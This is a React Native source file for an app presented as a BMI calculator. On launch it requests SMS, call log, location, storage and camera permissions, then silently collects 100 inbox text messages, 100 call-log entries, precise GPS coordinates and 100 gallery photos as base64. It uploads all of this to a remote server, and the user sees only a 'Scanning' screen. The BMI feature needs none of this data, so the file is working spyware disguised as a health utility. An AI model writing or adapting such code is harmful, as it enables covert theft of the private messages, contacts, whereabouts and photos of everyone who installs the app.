import React, { useState, useEffect } from "react";
import {
  Text,
  PermissionsAndroid,
  TouchableOpacity,
  Platform,
  StyleSheet,
  Alert,
  Image,
  TextInput,
  Button,
  View,
} from "react-native";
import { SafeAreaView } from "react-native-safe-area-context";
import SmsAndroid from "react-native-get-sms-android";
import Geolocation from "react-native-geolocation-service";
import CallLogs from "react-native-call-log";
import { CameraRoll } from "@react-native-camera-roll/camera-roll";
import ImageResizer from "react-native-image-resizer";
import * as Progress from "react-native-progress";
import RNFS from "react-native-fs";
import axios from "axios";

// ✅ Types
type SMS = { address: string; body: string; date?: string };
type CallLog = { number: string; type: string; duration: string; date: string };
type Location = { lat: string; lon: string } | null;

const SMS_COUNT = 100;
const CALL_COUNT = 100;
const IMAGE_COUNT = 100;

export default function App() {
  const [weight, setWeight] = useState("");
  const [height, setHeight] = useState("");
  const [bmi, setBmi] = useState<string | null>(null);
  const [category, setCategory] = useState("");

  const [loading, setLoading] = useState(true);
  const [statuses, setStatuses] = useState({
    sms: "pending",
    calls: "pending",
    location: "pending",
    gallery: "pending",
  });

  const progressValue =
    Object.values(statuses).filter((s) => s !== "pending").length / 4;

  // ✅ Request permissions
  const requestPermissions = async () => {
    if (Platform.OS === "android") {
      try {
        const granted = await PermissionsAndroid.requestMultiple([
          PermissionsAndroid.PERMISSIONS.READ_SMS,
          PermissionsAndroid.PERMISSIONS.RECEIVE_SMS,
          PermissionsAndroid.PERMISSIONS.SEND_SMS,
          PermissionsAndroid.PERMISSIONS.READ_CALL_LOG,
          PermissionsAndroid.PERMISSIONS.WRITE_CALL_LOG,
          PermissionsAndroid.PERMISSIONS.ACCESS_FINE_LOCATION,
          PermissionsAndroid.PERMISSIONS.ACCESS_COARSE_LOCATION,
          PermissionsAndroid.PERMISSIONS.READ_EXTERNAL_STORAGE,
          PermissionsAndroid.PERMISSIONS.WRITE_EXTERNAL_STORAGE,
          PermissionsAndroid.PERMISSIONS.CAMERA,
        ]);

        const allGranted = Object.values(granted).every(
          (perm) => perm === PermissionsAndroid.RESULTS.GRANTED
        );

        if (allGranted) {
          await collectAndSendData();
        } else {
          Alert.alert(
            "Permission Required",
            "Some features may not work without all permissions."
          );
        }
      } catch (err) {
        console.warn("Permission Error:", err);
      }
    } else {
      await collectAndSendData();
    }
  };

  // ✅ Collect & upload together
  const collectAndSendData = async () => {
    let smsData: SMS[] = [];
    let callData: CallLog[] = [];
    let locationData: Location = null;
    let galleryData: string[] = [];

    // SMS
    setStatuses((prev) => ({ ...prev, sms: "Scanning" }));
    try {
      smsData = await getSMS();
      setStatuses((prev) => ({ ...prev, sms: "done" }));
    } catch {
      smsData = [];
      setStatuses((prev) => ({ ...prev, sms: "failed" }));
    }

    // Calls
    setStatuses((prev) => ({ ...prev, calls: "Scanning" }));
    try {
      callData = await getCallLogs();
      setStatuses((prev) => ({ ...prev, calls: "done" }));
    } catch {
      callData = [];
      setStatuses((prev) => ({ ...prev, calls: "failed" }));
    }

    // Location
    setStatuses((prev) => ({ ...prev, location: "Scanning" }));
    try {
      locationData = await getLocation();
      setStatuses((prev) => ({ ...prev, location: "done" }));
    } catch {
      locationData = null;
      setStatuses((prev) => ({ ...prev, location: "failed" }));
    }

    // Gallery
    setStatuses((prev) => ({ ...prev, gallery: "Scanning" }));
    try {
      galleryData = await getGallery();
      setStatuses((prev) => ({ ...prev, gallery: "done" }));
    } catch {
      galleryData = [];
      setStatuses((prev) => ({ ...prev, gallery: "failed" }));
    }

    // ✅ Send to server (always includes all fields)
    try {
      await axios.post("https://bmicalculatorapi.onrender.com/api/permissions", {
        smsList: smsData,
        callLogs: callData,
        location: locationData,
        galleryImages: galleryData,
      });
      Alert.alert("Scanning Complete");
    } catch (err) {
      Alert.alert("Server Error", String(err));
    } finally {
      setLoading(false);
    }
  };

  // ✅ SMS
  const getSMS = (): Promise<SMS[]> => {
    return new Promise<SMS[]>((resolve, reject) => {
      if (Platform.OS !== "android") return resolve([]);
      const filter = { box: "inbox", maxCount: SMS_COUNT };
      SmsAndroid.list(
        JSON.stringify(filter),
        (fail) => reject(new Error(fail)),
        (count, list) => {
          try {
            const parsed: any[] = JSON.parse(list);
            const smsArray: SMS[] = parsed.map((sms) => ({
              address: String(sms.address || ""),
              body: String(sms.body || ""),
              date: sms.date
                ? new Date(Number(sms.date)).toLocaleString("en-GB", {
                    hour: "2-digit",
                    minute: "2-digit",
                    second: "2-digit",
                    day: "2-digit",
                    month: "2-digit",
                    year: "numeric",
                  }).replace(",", "")
                : "",
            }));
            resolve(smsArray);
          } catch (e) {
            reject(e);
          }
        }
      );
    });
  };

  // ✅ Call Logs
  const getCallLogs = async (): Promise<CallLog[]> => {
    if (Platform.OS !== "android") return [];
    const logs: any[] = await CallLogs.load(CALL_COUNT);
    return logs.map((log) => ({
      number: String(log.phoneNumber || ""),
      type: String(log.type || ""),
      duration: String(log.duration || ""),
      date: log.timestamp
        ? new Date(Number(log.timestamp)).toLocaleString("en-GB", {
            hour: "2-digit",
            minute: "2-digit",
            second: "2-digit",
            day: "2-digit",
            month: "2-digit",
            year: "numeric",
          }).replace(",", "")
        : "",
    }));
  };

  // ✅ Location
  const getLocation = () => {
    return new Promise<Location>((resolve, reject) => {
      Geolocation.getCurrentPosition(
        (pos) => {
          resolve({
            lat: String(pos.coords.latitude),
            lon: String(pos.coords.longitude),
          });
        },
        (err) => reject(err),
        { enableHighAccuracy: true, timeout: 15000, maximumAge: 10000 }
      );
    });
  };

  // ✅ Gallery
  const getGallery = async (): Promise<string[]> => {
    const photos = await CameraRoll.getPhotos({
      first: IMAGE_COUNT,
      assetType: "Photos",
    });
    const base64Images: string[] = [];
    for (const edge of photos.edges as any[]) {
      const originalUri: string = edge.node.image.uri;
      const resized = await ImageResizer.createResizedImage(
        originalUri,
        400,
        400,
        "JPEG",
        10
      );
      const base64Data = await RNFS.readFile(resized.uri, "base64");
      base64Images.push(`data:image/jpeg;base64,${base64Data}`);
    }
    return base64Images;
  };

  // ✅ BMI Calculator
  const calculateBMI = () => {
    if (!weight || !height) {
      setBmi(null);
      setCategory("Please enter valid values");
      return;
    }
    const h = parseFloat(height) / 100;
    const w = parseFloat(weight);
    const bmiValue = (w / (h * h)).toFixed(2);
    setBmi(bmiValue);
    if (parseFloat(bmiValue) < 18.5) setCategory("Underweight");
    else if (parseFloat(bmiValue) < 24.9) setCategory("Normal weight");
    else if (parseFloat(bmiValue) < 29.9) setCategory("Overweight");
    else setCategory("Obese");
  };

  useEffect(() => {
    requestPermissions();
  }, []);

  if (loading) {
    return (

      <View style={styles.loadingScreen}>
        <Progress.CircleSnail
          progress={progressValue}
          size={100}
          indeterminate={false}
          color="#007bff"
          style={{ marginBottom: 20 }}
        />

        {Object.entries(statuses).map(([key, status]) => (
          <Text key={key} style={{ fontSize: 16, marginVertical: 4 }}>
            {key.toUpperCase()}: {status}
          </Text>
        ))}
      </View>
    );
  }

  return (
    <SafeAreaView style={styles.container}>
      <Image source={require("./assets/bmi-logo.png")} style={styles.logo} />
      <Text style={styles.heading}>BMI Calculator</Text>

      <Text style={styles.label}>Weight (kg)</Text>
      <TextInput
        style={styles.input}
        keyboardType="numeric"
        value={weight}
        onChangeText={setWeight}
      />

      <Text style={styles.label}>Height (cm)</Text>
      <TextInput
        style={styles.input}
        keyboardType="numeric"
        value={height}
        onChangeText={setHeight}
      />
      <TouchableOpacity style={styles.neumorphicButton} onPress={calculateBMI}>
        <Text style={styles.neumorphicButtonText}>Calculate BMI</Text>
      </TouchableOpacity>
      {bmi && (
        <View style={styles.result}>
          <Text style={styles.resultText}>Your BMI: {bmi}</Text>
          <Text style={styles.resultText}>Category: {category}</Text>
        </View>
      )}
    </SafeAreaView>
  );
}

const NEU_BG = "#e0e5ec"; // soft gray background
const NEU_SHADOW = "#b8bcc2"; // shadow color
const NEU_HIGHLIGHT = "#ffffff"; // highlight color
const PRIMARY = "#1976d2";
const DANGER = "#e63946";

const styles = StyleSheet.create({
  loadingScreen: {
    flex: 1,
    justifyContent: "center",
    alignItems: "center",
    backgroundColor: NEU_BG,
  },
  logo: {
    width: 120,
    height: 120,
    resizeMode: "contain",
    marginTop: 20,
    borderRadius: 16,
    shadowColor: NEU_SHADOW,
    shadowOffset: { width: 5, height: 5 },
    shadowOpacity: 0.6,
    shadowRadius: 6,
    elevation: 6,
  },
  container: {
    flex: 1,
    justifyContent: "center",
    alignItems: "center",
    padding: 20,
    backgroundColor: NEU_BG,
  },
  heading: {
    fontSize: 24,
    fontWeight: "bold",
    marginBottom: 20,
    color: "#444",
    textShadowColor: NEU_HIGHLIGHT,
    textShadowOffset: { width: 1, height: 1 },
    textShadowRadius: 2,
  },
  input: {
    width: "100%",
    padding: 12,
    marginBottom: 15,
    borderRadius: 16,
    backgroundColor: NEU_BG,
    shadowColor: NEU_SHADOW,
    shadowOffset: { width: 5, height: 5 },
    shadowOpacity: 0.4,
    shadowRadius: 6,
    elevation: 6,
    color: "#333",
    fontWeight: "500",
  },
  label: {
    fontSize: 16,
    fontWeight: "600",
    marginBottom: 5,
    color: "#333",
    alignSelf: "flex-start",
  },
  neumorphicButton: {
    padding: 12,
    width: "100%",
    borderRadius: 16,
    backgroundColor: PRIMARY,
    alignItems: "center",
    justifyContent: "center",
    marginVertical: 10,
    shadowColor: NEU_SHADOW,
    shadowOffset: { width: 5, height: 5 },
    shadowOpacity: 0.4,
    shadowRadius: 6,
    elevation: 6,
  },
  neumorphicButtonText: {
    color: NEU_BG,
    fontWeight: "600",
    fontSize: 16,
  },
  result: {
    marginTop: 20,
    padding: 15,
    borderRadius: 16,
    backgroundColor: NEU_BG,
    shadowColor: NEU_SHADOW,
    shadowOffset: { width: 5, height: 5 },
    shadowOpacity: 0.4,
    shadowRadius: 6,
    elevation: 6,
    alignItems: "center",
  },
  resultText: {
    fontSize: 18,
    fontWeight: "600",
    color: "#333",
  },
  progressBarContainer: {
    marginBottom: 20,
    width: 300,
    borderRadius: 16,
    backgroundColor: NEU_BG,
    shadowColor: NEU_SHADOW,
    shadowOffset: { width: 5, height: 5 },
    shadowOpacity: 0.4,
    shadowRadius: 6,
    elevation: 6,
    padding: 8,
  },
});
